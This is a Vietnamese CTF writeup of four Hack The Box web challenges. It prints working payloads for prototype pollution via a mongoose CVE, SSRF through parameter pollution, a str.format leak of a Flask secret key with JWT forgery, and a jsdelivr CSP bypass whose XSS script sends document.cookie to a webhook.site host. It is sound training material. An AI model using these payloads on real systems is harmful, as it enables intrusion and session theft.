---
title: "HACK THE BOX"
date: 2026-09-01
updated: 2026-12-11
description: "Four Hack The Box web challenges: Secure Notes, Offlinea, Cursed Secret Party and PDFy. The latest writeup looks at SSRF in a web-to-PDF converter."
tags: [CTF challenge, Hack The Box]
category: writeup
lang: vi
---

## Secure Notes
### Phân tích
![image](/research/lab-notes/rkZJA7mOGx.png)
**Description**: We built this note-taking app to be so simple, there can't possibly be any bugs. We even added a door to claim the flag. However, only those who knock from inside may enter!
- Dockerfile
- ![image](/research/lab-notes/rkg9CmmOGg.png)
Có thể thấy db sử dụng là mongodb, có vẻ bài này sẽ liên quan đến NoSQL injection. Ngoài ra flag nằm trong biến môi trường, server chạy `nodejs`

Logic chính của chall nằm tại `app.js`, ngoài ra phần `package.json` cho ta biết thêm vài thông tin
![image](/research/lab-notes/r1Dq1Vmdfe.png)
Dependencies gồm `express` và `mongoose` -> hỗ trợ tạo api cũng kết nối database
- app.js

```javascript
const express = require('express');
const mongoose = require('mongoose');

const port = process.env.PORT ?? 3000;
const app = express();

const main = async () => {
    try {
        const uri = 'mongodb://localhost:27017/app';
        await mongoose.connect(uri);
        app.listen(port, () => {
            console.debug(`Server started on port ${port}`);
        });
    } catch (error) {
        console.error(error);
        process.exit(1);
    }
};

const Note = mongoose.model('Note', new mongoose.Schema({
    title: String,
    content: String,
}));
```
Đoạn này cho ta thấy được app dc connect với mongodb qua uri `mongodb://localhost:27017/app` , hơn nữa ta thấy document `Note` được tạo ra và được định nghĩa với 2 field `title` và `content`
Ta cùng đến với logic để access flag
```javascript
app.get('/flag', (req, res) => {
    const remoteAddress = req.connection.remoteAddress;
    if (remoteAddress === '127.0.0.1' || remoteAddress === '::1' || remoteAddress === '::ffff:127.0.0.1') {
        res.send(process.env.FLAG ?? 'HTB{f4k3_fl4g_f0r_t3st1ng}');
    } else {
        res.status(403).json({ Message: 'Access denied' });
    }
});
```
Đoạn này ta có một logic check ip khá an toàn khi kiểm tra tầng tcp/socket với `req.connection.remoteAddress` thay vì `req.ip` vậy nên các host header sẽ ko sử dụng để bypass được. Cái này khá khớp với hint `We built this note-taking app to be so simple, there can't possibly be any bugs. We even added a door to claim the flag. However, only those who knock from inside may enter!`.
Kiểm tra qua các endpoint thì ta thấy có một sink khá rõ ràng ở đây
### Sink
![image](/research/lab-notes/r1sibBQuzl.png)
Khi mà param `noteId` từ request đi qua hàm `find` -> khá rõ là sink NoSQL injection
Mình đã thử gửi POST vào `/update` để kiểm tra với payload
```json
{
  "noteId": {"$ne": null},
  "title": "lmao",
  "content": "lmao"
}
```
Và nhận được kết quả trả về các field `noteId` đã dc tạo ra
```json
[{"_id":"6a955ff96711eca4300dee5a","title":"lmao","content":"lmao","__v":0},{"_id":"6a9562e56711eca4300dee6f","content":"1","__v":0},{"_id":"6a956dfd6711eca4300dee86","title":"test","__v":0},{"_id":"6a956f036711eca4300dee8c","content":"heck","__v":0},{"_id":"6a95702d6711eca4300dee92","content":"","__v":0}]
```
Nhưng mình không thấy có trường flag nào được ẩn giấu, có vẻ đây không phải bug chính của bài vì chỉ mình nó ko thể giúp ta RCE để read flag luôn được.
### CVE-2023-3696
Sau đó mình có nhìn lại phần dependencies và research `mongoose 7.2.4` Thì mình phát hiện có một CVE critical tại phiên bản này đó là [CVE-2023-3696](https://security.snyk.io/vuln/SNYK-JS-MONGOOSE-5777721)
Đó là việc cho phép user sở hữu object thông qua hàm `findByIdAndUpdate` , và trigger ra toán tử `$rename` chall sử dụng lib `Express` nên hoàn toàn khợp với CVE này để có một primitive to RCE
- POC của CVE
```javascript
import { connect, model, Schema } from 'mongoose';

await connect('mongodb://127.0.0.1:27017/exploit');

const Example = model('Example', new Schema({ hello: String }));

const example = await new Example({ hello: 'world!' }).save();
await Example.findByIdAndUpdate(example._id, {
    $rename: {
        hello: '__proto__.polluted'
    }
});

// this is what causes the pollution
await Example.find();

const test = {};
console.log(test.polluted); // world!
console.log(Object.prototype); // [Object: null prototype] { polluted: 'world!' }

process.exit();
```
Tác giả tạo ra một schema với trường `hello` , sau đó qua hàm `findByIdAndUpdate`, sử dụng toán tử `$rename` để đổi trường `hello` thành `__proto__.polluted`. Trigger qua `Example.find()` khi ở các version cũ , `mongoose` không validate các keyword nguy hiểm từ đó nó đọc key `__proto__.polluted`và gán giá trị `'world'` và thuộc tính polluted của `__proto__` . Từ đó sửa cấu trúc gốc của Obj trong `nodeJS`. 

- Ta sẽ thử test Poc này
Tiến hành tạo một note với title: lmao, sau đó update

```http
POST /update

{"noteId":"6a96ed246711eca4300dee9a",
"$rename": {
    "title": "__proto__.polluted"
  }}
```
![image](/research/lab-notes/rkURpv4Ozx.png)
Ta thấy title đã bị set thành null, ta cần vào docker để kiểm tra kĩ hơn bằng cách chui vào database
```bash
docker exec -it [container_name] sh
mongosh mongodb://localhost:27017/app
```
```text
app> db.notes.find({ _id: ObjectId("6a96ed246711eca4300dee9a") })
[
  {
    _id: ObjectId('6a96ed246711eca4300dee9a'),
    content: 'lmao',
    __v: 0,
    ['__proto__']: { polluted: 'lmao' }
  }
]
```
vậy là thuộc tính pollute đã được set value là `lmao` -> confirm CVE
Phần còn lại để giải quyết bài này có 2 hướng đó là RCE sau đó reverse shell để lấy flag và cách bypass `remote address` Thì cách thứ 2 dễ dàng hơn
### Shadowing property
Ban đầu mình nghĩ đơn giản và chọn gadget nhưng bị sai mất cụ thể
```json
{
  "__proto__": {
    "remoteAddress": "127.0.0.1"
  }
}
```
Mình định rewrite lại remoteAddress để có thể truy cập trực tiếp và lấy flag với eviden
```text
app> db.notes.find({ _id: ObjectId("6a9562e56711eca4300dee6f") })
[
  {
    _id: ObjectId('6a9562e56711eca4300dee6f'),
    content: '1',
    __v: 0,
    ['__proto__']: { remoteAddress: '127.0.0.1' }
  }
]
```
Nhưng `/flag` vẫn trả `Access denied` 
Sau khi mình tìm hiểu thì đó là do cơ chế property shadowing khi một thuộc tính trùng tên với prototype chain ví dụ:
```javascript
//sample obj
const prototypeObj = {
  mauSac: 'đỏ',
  soBanh: 4
};

const xeCuaToi = Object.create(prototypeObj);

// Lúc này, xeCuaToi không tự có thuộc tính 'mauSac', nó lấy từ prototype
console.log(xeCuaToi.mauSac); // Output: 'đỏ'

//  Ta gán trực tiếp một thuộc tính cùng tên cho xeCuaToi
xeCuaToi.mauSac = 'xanh';

// Thuộc tính 'mauSac' trực tiếp trên xeCuaToi đã CHE KHUẤT thuộc tính 'mauSac' trên prototype
console.log(xeCuaToi.mauSac); // Output: 'xanh'

// Thuộc tính trên prototype không bị xóa, nó chỉ bị che mất
console.log(Object.getPrototypeOf(xeCuaToi).mauSac); // Output: 'đỏ'
```
Như vậy thì thuộc tính prototype cùa remoteAddrss đã ko bị overide nên ta ko access dc flag.
### Node.js Socket Internals
Ta cần xem kĩ hơn các mà remoteAddress hoạt động
```javascript
// From Node.js net.js
Socket.prototype.__defineGetter__('remoteAddress', function() {
    return this._peername && this._peername.address;
});
```
Khi gọi `req.connection.remoteAddress` , hàm này sẽ chạy
- Kiểm tra đối tượng socket của đối tượng `this` xem có chứa đối tượng `_peername` hay ko, nếu có thì return `this._peername.address` nếu ko thì `undefined`. Điều này có thể giải thích cho rõ hơn việc rewrite remoteAddress fail

Do `Socket.prototype` nằm sát đối tượng thực tế `req.connection` hơn là `Object.prototype` nên getter này đã shadow value remoteAddress tại Object.prototype
=> Vậy nên để việc pollute thành công ta cần pollute thuộc tính `_peername`, vì mỗi lần chạy getter đều kiểm tra thuộc tính this, nếu ta pollute được thì sẽ return được `this._peername.address` từ đó bypass remoteaddress
### Exploit
Ta cần tạo title chứa `127.0.0.1` để set giá trị cho thuộc tính _peername khi pollute, sau đó pollute với `$rename`
```json
{
    "noteId":"6a957091150dad3ae2261973",
    "$rename": {
        "title": "__proto__._peername.address"
    }
}
```
Lúc này ta đã tạo ra thuộc tính peername dc defined
```json
{__proto__: {_peername: {address: "127.0.0.1"}}}
```
nên `req.connection.remoteAddress` sẽ trả `this._peername.address`
Sau khi rename , ta tiến hành access `/flag` và get the flag

![image](/research/lab-notes/H16cZKVuMl.png)

## Offlinea
> **Challenge Scenario**
In a world without internet, information has a new price. One secret. One look. What are you willing to trade?

### Phân tích
- Dockerfile
```dockerfile
FROM python:3.12-slim-bookworm
EXPOSE 8000
USER root
RUN apt-get update && apt-get install -y php supervisor php-curl wget 
COPY requirements.txt .
RUN python3 -m pip install -r requirements.txt
RUN wget -O chrome.deb "https://dl.google.com/linux/direct/google-chrome-stable_current_amd64.deb"  
RUN chmod +x chrome.deb
RUN dpkg -i chrome.deb || apt-get -f install -y
COPY flag.txt /flag.txt
WORKDIR /app
COPY challenge /app
COPY config/supervisord.conf /etc/supervisord.conf
CMD  ["/usr/bin/supervisord", "-c" ,"/etc/supervisord.conf"]
```
Phần dockẻ cho ta một vài thông tin như backend sử dụng python slim, có sử dụng `wget` cũng như `chrome.deb` cho ta thấy có vẻ đây là một bài liên quan đến bot. Ngoài ra flag nằm tại `/flag.txt`

- file config cho ta những thông tin sau

```ini
[program:php-frontend]    -> php front end
directory=/app/service
command=php -S 0.0.0.0:8000  -> public port
autostart=true
user=root
priority=1000
stdout_logfile=/dev/stdout
stdout_logfile_maxbytes=0
stderr_logfile=/dev/stderr
stderr_logfile_maxbytes=0

[program:db-initializer]
directory=/app/internal
command=python3 init_db.py    -> database
autostart=true
autorestart=false
user=root
priority=1001
startsecs=0

[program:flask-backend]      -> back-end sử dụng flask
directory=/app/internal      -> backend chỉ nằm trong internal , ko public
command=python3 app.py
autostart=true
user=root
priority=1002
stdout_logfile_maxbytes=0
stderr_logfile=/dev/stderr
stderr_logfile_maxbytes=0
```
Phần service , tại `bartender.php`

![image](/research/lab-notes/S1YmdxouGl.png)

Server cấu hình một con bot scraper tại `http://127.0.0.1:5000/generate?`, nó sẽ đi fetch tham số `url` được user truyền vào qua method `GET`
```php
if ($_SERVER["REQUEST_METHOD"] == "GET") {
    $urlunsanitized = $_GET['url'];
    if (!no_way_trick_me($urlunsanitized)) {
        header('location: /pdfs/no_way.pdf');
 	exit();
}
    $t = time();
    $final_url = $api_scraper.$_SERVER['QUERY_STRING']."&time=".$t;
    $ch = curl_init();
    curl_setopt($ch, CURLOPT_URL, $final_url);
    curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
    $response = curl_exec($ch);
    
    if(curl_getinfo($ch, CURLINFO_HTTP_CODE) == 200){
        sleep(5);
        header('location: /pdfs/results-'.$t.'.pdf');
	exit();
    }
    else{
        header('location: /pdfs/no_way.pdf');
    exit();
    }
}    
else {
    die('Request politely using GET method only.');
}
```
- Tại đây server có cấu hình một lớp phòng thủ là hàm `no_way_trick_me` trong đó nếu trả false sẽ redirect sang `/pdfs/no_ways.pdf`
- Thử kiểm tra một vài thông tin với file này ta thấy tất cả đều bình thường ngoài title là `127.0.0.1:8000/bartender.php` trông khá lạ , có thể là một hint gì đó với endpoint này, ngoài ra file này trả text `Dont try to trick me!`
![image](/research/lab-notes/H1TVxWiOMe.png)
- Quay lại với logic nhánh else , nếu thỏa mãn điều kiện, phần raw url sẽ scrap vào file `/pdf/results-time.pdf` (Nếu thỏa mãn remote url trả 200 code)

Ta sẽ xem thêm cách vận hành của hàm validate
```php
function no_way_trick_me($url) {
    $private_ranges = [
        '127.0.0.0/8',
        '10.0.0.0/8',     
        '172.17.0.0/12',
        '192.168.0.0/16',
        '0.0.0.0/8',
        '169.254.0.0/16',
        '::1/128',
        'fe80::/10'

    ];
    $info = parse_url($url);
    $host = strtolower($info['host']);
    $ip = gethostbyname($host);
    if($host === ''){
        return false;
    }
    if (url_check($url) === false){
        return false;
    }
    if (false !== filter_var($host, FILTER_VALIDATE_IP)) {
        if (false === filter_var($host, FILTER_VALIDATE_IP, FILTER_FLAG_NO_PRIV_RANGE | FILTER_FLAG_NO_RES_RANGE)) {
            return false;
        }
    }
    if (!in_array($info['scheme'], ['https', 'http'])) {
        return false;
    }
    if (preg_match('/[{}]/', $url)) {
        return false;
    }
    foreach ($private_ranges as $range) {
        if (ip_in_range($ip, $range)) {
            return false;
        }
    }
    return true;
}
```
- Có thể thấy dải ip nội bộ bị filter khá kĩ, từ đầu , `127` , `10` ,`169` cho đến ipv4 ,ipv6 hay một số internal ip khác
- Ngoài ra nếu truyền một domain thì cũng sẽ được phân giải ra ip cụ thể rồi đi qua hàm check ip nội bộ là `filter_var` , hàm này có chức năng sau
- ![image](/research/lab-notes/SJmf7bj_fx.png)
Việc này làm cho bộ filter trở nên cực kì gắt

Tại phần internal, trước hết file `init_db.py`
```python
import sqlite3

def read_flag():
    with open ("../../flag.txt",'r') as f:
        content = f.read()
    return content

def create_database_from_sql(db_filename):
    try:
        conn = sqlite3.connect(db_filename)
        cursor = conn.cursor()
        sql_script = '''
        CREATE table IF NOT EXISTS secrets (
            id INTEGER PRIMARY KEY AUTOINCREMENT,
            name TEXT NOT NULL,
            secret TEXT NOT NULL
        );

        CREATE TABLE IF NOT EXISTS history (
            id INTEGER PRIMARY KEY AUTOINCREMENT,
            url TEXT NOT NULL,
            timestamp DATETIME DEFAULT CURRENT_TIMESTAMP
        );
        '''
        cursor.executescript(sql_script)
        conn.commit()

    except sqlite3.Error as e:
        print(f"An error occurred: {e}")
    finally:
        if conn:
            conn.close()
create_database_from_sql('history.db')
conn = sqlite3.connect('history.db')
query ="INSERT INTO secrets (name, secret) VALUES (?, ?)"
values = ('oldest_user_of_bartender', read_flag())
conn.execute(query, values)
conn.commit()
conn.close()
```
Tại đây flag được ghi vào bẳng `secret`, ngoài ra ta thấy thêm bảng `history` để lưu lịch sử mà bot scrape được
Phần `app.py` trước hết trong internal ta thấy có 3 routes
```python
@app.route('/bartender', methods=['GET'])
@token_required
def protected_memory():
    conn = sqlite3.connect('history.db')
    cursor = conn.cursor()
    cursor.execute("SELECT name, secret FROM secrets")
    secrets = cursor.fetchall()
    conn.close()
    secrets_list = []
    for name, secret in secrets:
        secrets_list.append({'name': name, 'secret': secret})
    return jsonify({'secrets': secrets_list}), 200

@app.route('/generate', methods=['GET'])
def scrape():
    name = escape(request.args.get('name'))
    timestamp=request.args.get('time')
    url = request.args.get('url')
    secret = escape(request.args.get('secret'))
    if not validate_url(url):
        return jsonify({'error':'invalid url provided'}),400
    if not name or not secret:
        return jsonify({'error':'No tricks traveller'}),400
    if(peek_website(url,timestamp) == True):
        conn = sqlite3.connect('history.db')
        cursor = conn.cursor()
        cursor.execute("INSERT INTO secrets (name, secret) VALUES (?, ?)", (name, secret))
        conn.commit()
        conn.close()
        return jsonify({'success':'task completed'}),200
    else:
        return jsonify({'error':'task failed'}),500

@app.route('/logs', methods=['GET'])
def logs():
        query = f"SELECT * from history"
        try:
            conn = sqlite3.connect('history.db')
            cursor = conn.cursor()
            cursor.execute(query)
            rec = cursor.fetchall()
            log = logify(rec)
            conn.close()
            return render_template("bartender.html",log_data=log)

        except sqlite3.Error as e:
            return jsonify({'error','An error occured while handling memory'})
```
- Trong đó chỉ route `/bartender` là cần auth , 2 route còn lại thì không
- Đáng chú ý ta thấy route `bartender` sẽ là nơi ta lấy được flag qua tham số `secret`
- route `generate` sẽ ghi lại kết quả mỗi lần fetch vào database
- route `logs` sẽ cho ta xem các bản ghi trong `history.db`

Ta cần xem thêm cách auth của route bartender
```python
app.config['SECRET_KEY'] = os.urandom(32).hex()
def token_required(f):
    @wraps(f)
    def decorated(*args, **kwargs):
        token = request.args.get('token')
        if not token:
            return jsonify({'message': 'Token is missing!'}), 401
        try:
            data = jwt.decode(token, app.config['SECRET_KEY'], algorithms=["HS256"])
            print(data)
            if not data.get('is_admin') and data.get('username') == 'bartender':
                return jsonify({'message': 'Admin access required!'}), 403
        except Exception:
            return jsonify({'message': 'Token is invalid!'}), 401
        return f(*args, **kwargs)
    return decorated
```
server sử dụng `pyjwt` để auth , token này phải được kí bằng một secret_key random 32hex -> ko thể brute force , để forge ta cần tìm cách leak được `SECRET_KEY`

```python
def validate_url(url):
    parsed_url = urlparse(url)
    protocol = parsed_url.scheme
    if protocol not in ['http', 'https']:
        return False
    if url is None:
        return False
    else:
        return True
def is_request_safe(url, min_ttl=40):
    hostname = urlparse(url).hostname or url
    try:
        ipaddress.ip_address(hostname)
        return True
    except ValueError:
        pass
    resolver = dns.resolver.Resolver(configure=False)
    resolver.nameservers = ['8.8.8.8']
    try:
        answer = resolver.resolve(hostname, 'A')
        current_ttl = answer.rrset.ttl
        
        if current_ttl >= min_ttl:
            return True
        else:
            return False
    except Exception as e:
        return False
    
def logify(rec):
    row_separator = '\n'
    history = [f"ID: {row[0]} | URL: {row[1]} | Timestamp: {row[2]}" for row in rec]
    history_1 = row_separator.join(history)
    log = history_1.format(logify=logify)
    return log
```
- Còn 3 hàm logic với hàm `validate_url` để check cheme
- `is_request_safe` sinh ra để chống kĩ thuật dns rebinding bằng cách cấu hình DNS resolver độc lập bằng cách sử dụng máy chủ DNS của google
```python
resolver = dns.resolver.Resolver(configure=False)
resolver.nameservers = ['8.8.8.8']
...
        answer = resolver.resolve(hostname, 'A') # Phân tích TTL
        current_ttl = answer.rrset.ttl
        
        if current_ttl >= min_ttl: #default 40 -> tránh việc rebinding cần TTL = 0    
            return True
```
Phải nói chall này chặn SSRF khá mạnh, nhưng mình để ý là server được chạy bằng 2 ngôn ngữ khác nhau. Trong khi front-end là `PHP` thì backed lại là `flask`, điều này có thể dẫn tới việc hành vi xử lí của 2 service sẽ khác nhau có thể dẫn tới một cách bypass khác
trước hết ta sẽ thử với
```http
/bartender.php?url=https%3A%2F%2Fwww.youtube.com%2F&secret=1&name=1
```
![image](/research/lab-notes/B1RkcasdGx.png)
Ta nhận được result là việc crawl được source của ytb

Ta sẽ thử lại với
```http
/bartender.php?url=https%3A%2F%2Fwww.youtube.com%2F&secret=1&name=1&url=https%3A%2F%2Fapp.hackthebox.com%2F
```
![image](/research/lab-notes/ByCbo6suzl.png)

flask-backend lấy tham số url đầu tiên , ta cần xem front-end sẽ kiểm tra ở tham số nào với tham số thứ 2 là `http://127.0.0.1/`
```http
/bartender.php?url=https%3A%2F%2Fwww.youtube.com%2F&secret=1&name=1&url=http%3A%2F%2F127.0.0.1%2F
```
```http
HTTP/1.1 302 Found
Host: localhost:8000
Date: Mon, 07 Sep 2026 05:28:45 GMT
Connection: close
X-Powered-By: PHP/8.2.33
location: /pdfs/no_way.pdf                 -> Front end handle tham số thứ 2
Content-type: text/html; charset=UTF-8
```
Như vậy 2 service có 2 cách xử lí khác nhau nên ta sẽ có ý tưởng bypass đó là chèn internal ip vào tham số url đầu tiên.
Ta sẽ thử crawl `/logs`
```http
/bartender.php?url=http%3A%2F%2F127.0.0.1%3A5000%2Flogs&secret=1&name=1&url=https%3A%2F%2Fwww.youtube.com%2F
```
![image](/research/lab-notes/ByTJ66sdfx.png)
Còn 2 endpoint internal nữa là
- `/bartender` -> require tham số token (Auth)
- `/generate` -> cho ta ghi thêm các records vào phần logs (ko cần Auth)

### Python format string vulnerability
Để lấy được flag ta cần access vào `bartender` mà để vào dc đây ta cần secret_key để sign token , trong hint cũng có nhắc đên việc ta cần làm gì đó để leak được token `One secret. One look. What are you willing to trade?`
nhìn lại các route thì mình thấy có một hàm mà mình chưa hiểu lắm đó là `logify`  , tiến hành research thì mình phát hiện hàm này có chứa lỗ hổng [Python format string](https://www.geeksforgeeks.org/python/vulnerability-in-str-format-in-python/) qua `str.format()` 
```python
def logify(rec):
    row_separator = '\n'
    history = [f"ID: {row[0]} | URL: {row[1]} | Timestamp: {row[2]}" for row in rec]
    history_1 = row_separator.join(history)
    log = history_1.format(logify=logify)    <- đây là một sink của ssti
    return log
```
Lỗ hổng này có thể giúp ta leak được `SECRET_KEY`
Cụ thể đối số `logify` trỏ tới hàm `logify` , nên ta chỉ có thể leo cây từ `logify` lên biến toàn cục, từ đó lấy secret key tại `app.config['SECRET_KEY']`
Payload
```python
{logify.__globals__[app].config[SECRET_KEY]}
```
Khi đó log sẽ trở thành 
`"....{logify.__globals__[app].config[SECRET_KEY]}".format(logify=logify)`
### Exploit
```http
GET /bartender.php?url=http%3A%2F%2F127.0.0.1%3A5000%2F%3Fx%3D%7Blogify.__globals__%5Bapp%5D.config%5BSECRET_KEY%5D%7D&secret=1&name=1&url=https%3A%2F%2Fwww.youtube.com%2F HTTP/1.1
```
truy cập logs
```http
GET /bartender.php?url=http%3A%2F%2F127.0.0.1%3A5000%2Flogs&secret=1&name=1&url=https%3A%2F%2Fwww.youtube.com%2F HTTP/1.1
```

Ta nhận được secret_key
```text
Log
ID: 1 | URL: http://127.0.0.1:5000/?x=cef21c794c66e41d8946c71ae87d6df141988fa6c028097db4a05985fc4f7e47 | Timestamp: 2026-09-07 10:36:05
```
Forge token
```python
import jwt

secret = "cef21c794c66e41d8946c71ae87d6df141988fa6c028097db4a05985fc4f7e47"
payload = {
    "username": "bartender","is_admin": True
}
token = jwt.encode(payload, secret, algorithm="HS256")
print(token)
# eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJ1c2VybmFtZSI6ImJhcnRlbmRlciIsImlzX2FkbWluIjp0cnVlfQ.QBek4IiBQYvrsmDQlUovpn-_H9_QWgc82-yO-nBjsk0
```
access tới `/bartender`
```http
GET /bartender.php?url=http%3A%2F%2F127.0.0.1%3A5000%2Fbartender%3Ftoken%3DeyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJ1c2VybmFtZSI6ImJhcnRlbmRlciIsImlzX2FkbWluIjp0cnVlfQ.QBek4IiBQYvrsmDQlUovpn-_H9_QWgc82-yO-nBjsk0&secret=1&name=1&url=https%3A%2F%2Fwww.youtube.com%2F HTTP/1.1
```
![image](/research/lab-notes/SJnq4M2OMe.png)

Reference:
- https://www.w3schools.com/python/ref_string_format.asp
- https://lucumr.pocoo.org/2016/12/29/careful-with-str-format/

## Cursed Secret Party
![image](/research/lab-notes/rk6jZHWJQe.png)

### Phân tích
```dockerfile
FROM node:18-bookworm-slim

# Install packages
RUN apt-get update \
    && apt-get install -y wget supervisor gnupg \
    && wget -q -O - https://dl-ssl.google.com/linux/linux_signing_key.pub | apt-key add - \
    && sh -c 'echo "deb [arch=amd64] http://dl.google.com/linux/chrome/deb/ stable main" >> /etc/apt/sources.list.d/google.list' \
    && apt-get update \
    && apt-get install -y google-chrome-stable libxss1 libxshmfence-dev \
    --no-install-recommends \
    && rm -rf /var/lib/apt/lists/*

# Setup app
RUN mkdir -p /app

# Add application
WORKDIR /app
COPY challenge .

# Add Flag
COPY flag.txt /flag.txt

# Install dependencies
RUN yarn

# Setup superivsord
COPY config/supervisord.conf /etc/supervisord.conf

# Expose the port node-js is reachable on
EXPOSE 1337

# Start the node-js application
CMD ["/usr/bin/supervisord", "-c", "/etc/supervisord.conf"]
```
Dockerfile cho ta thấy challenge viết bằng nodejs có package chrome được tải về, đặc trưng của những challenge có bot. Ngoài ra flag đặt tại /flag.txt 

Phần xử lý jwt tại helpers trong đó `APP_SECRET` là chuỗi hax random 69 bytes ko thể brute được
```javascript
const jwt = require('jsonwebtoken');
const crypto = require('crypto');
const APP_SECRET = crypto.randomBytes(69).toString('hex');

module.exports = {
	sign(data) {
		data = Object.assign(data);
		return (jwt.sign(data, APP_SECRET, { algorithm:'HS256' }))
	},
	async verify(token) {
		return (jwt.verify(token, APP_SECRET, { algorithm:'HS256' }));
	}
}
```
export ra 2 hàm `sign` và `verify`. Ta thử search xem 2 hàm này có được sử dụng đúng hay không
![image](/research/lab-notes/r1n8JIWy7l.png)
Hàm bày được sử dụng trong bot.js để sign với `usernmae=admin` , `role=admin`, và `flag`. Có vẻ bài này ta cần tìm bug xss để get flag trong session bot (không có `httpOnly=true`)
Ngoài ra chức năng của bot như sau
-  mở browse tại `/admin` -> timeout 5s
-  Sau đó gọi `/admin/delete_all` để xóa các record

![image](/research/lab-notes/H1F4xIWk7x.png)
Tiếp theo hàm verify được sử dụng trong `AuthMiddleware` để auth

![image](/research/lab-notes/HJU0xL-k7e.png)
Hàm visit của bot được gọi tại `/api/submit` sau khi db ghi các field `halloween_name, email, costume_type, trick_or_treat` và bảng `party_requests`. Các field này là user_input. Có thể kiểm tra xss tại đây

### CSP bypass
```javascript
app.use(function (req, res, next) {
    res.setHeader(
        "Content-Security-Policy",
        "script-src 'self' https://cdn.jsdelivr.net ; style-src 'self' https://fonts.googleapis.com; img-src 'self'; font-src 'self' https://fonts.gstatic.com; child-src 'self'; frame-src 'self'; worker-src 'self'; frame-ancestors 'self'; form-action 'self'; base-uri 'self'; manifest-src 'self'"
    );
    next();
});
```
Tại main ta thấy server có cấu hình CSP, tiến hành check tại https://csp-evaluator.withgoogle.com/
![image](/research/lab-notes/HkwrfIbJXe.png)
Ta thấy được `script-src` có allowlist domain `cdn.jsdelivr.net`. Mình có đọc được tại [bypass-csp-jsdelivr](https://ian.nl/blog/bypass-csp-jsdelivr) cho ta các bypass bằng cách tạo repo có file js sau đó mở bằng `https://cdn.jsdelivr.net/gh/USERNAME/REPOSITORY@COMMIT_HASH/FILE_PATH` sẽ giúp ta excute script từ chính domain này

Ta cần tìm source có thể render HTML
![image](/research/lab-notes/r1dW4IWJ7x.png)
Đây chính là sink có thể render HTML, trong khi các template của sử dụng `{{}}` để tự động escape các char nguy hiểm. thì syntax `| safe` lại báo chuỗi này an toàn và có thể render HTML.

### Exploit
ta tiến hành tạo một repo với file `exploit.js` nội dung
```javascript
fetch('https://webhook.site/ba970b96-508e-4d79-8b29-45a987954c90?c=' + document.cookie)
```
Thì link tương ứng sẽ là `https://cdn.jsdelivr.net/gh/h3n1s3/CSP-bypass@main/exploit.js`
![image](/research/lab-notes/SJicBI-yQg.png)
![image](/research/lab-notes/HJ4wuL-JQx.png)
with `halloween_name=<script src="https://cdn.jsdelivr.net/gh/h3n1s3/CSP-bypass@main/exploit.js"></script>`

Sau đó check webhook
![image](/research/lab-notes/r1UeK8-yXx.png)

Decode và ta nhận được flag
![image](/research/lab-notes/ryHSFLWk7l.png)

## PDFy

> **Challenge Scenario**
>
> Welcome to PDFy, the exciting challenge where you turn your favorite web pages into portable PDF documents! It's your chance to capture, share, and preserve the best of the internet with precision and creativity. Join us and transform the way we save and cherish web content!

### recon

Description cho ta biết cần đọc được file mục tiêu để get flag.

![Giao diện PDFy và bản PDF một trang của Google trong khung xem trước](/research/lab-notes/HyNsp4tlQg.png)

Challenge chỉ có một chức năng send url và ta sẽ nhận được screenshot từ trang đó. Ở lần thử đầu, có vẻ scheme `file` bị block.

![Phản hồi đầu tiên của PDFy với thông báo Malformed url](/research/lab-notes/SkvV0EtxQl.png)

Ở lần thử tiếp theo, nó throw ra lỗi đáng chú ý.

![Phản hồi thứ hai báo lỗi khi gen PDF bằng wkhtmltopdf](/research/lab-notes/Sygs0NYlQx.png)

Lỗi này cho ta biết backend đang sử dụng thư viện `wkhtmltopdf` để gen PDF trong đó url do user kiểm soát.

![Document properties của file PDF, trường Application ghi wkhtmltopdf 0.12.5](/research/lab-notes/SyDAkHtl7x.png)

Xem properties của bản pdf ta thấy challenge sử dụng `wkhtmltopdf 0.12.5`, tiến hành searching ta nhận được [CVE-2022-35583](https://nvd.nist.gov/vuln/detail/CVE-2022-35583) liên quan đến SSRF. Nhưng challenge này lại có thêm bộ filter nữa.

![Bản PDF chỉ hiện một khung trống ở góc trên bên trái, được khoanh đỏ](/research/lab-notes/SJ9PLSFeXg.png)

Nhưng nó chỉ hiện cái frame mà ko hề chuyển hướng. Đây có thể là do cơ chế HTTP của `wkhtmltopdf` chặn đọc local file.

[Bản writeup gốc của mình trên HackMD](https://hackmd.io/@henise/S1mFsBQvMx#PDFy)
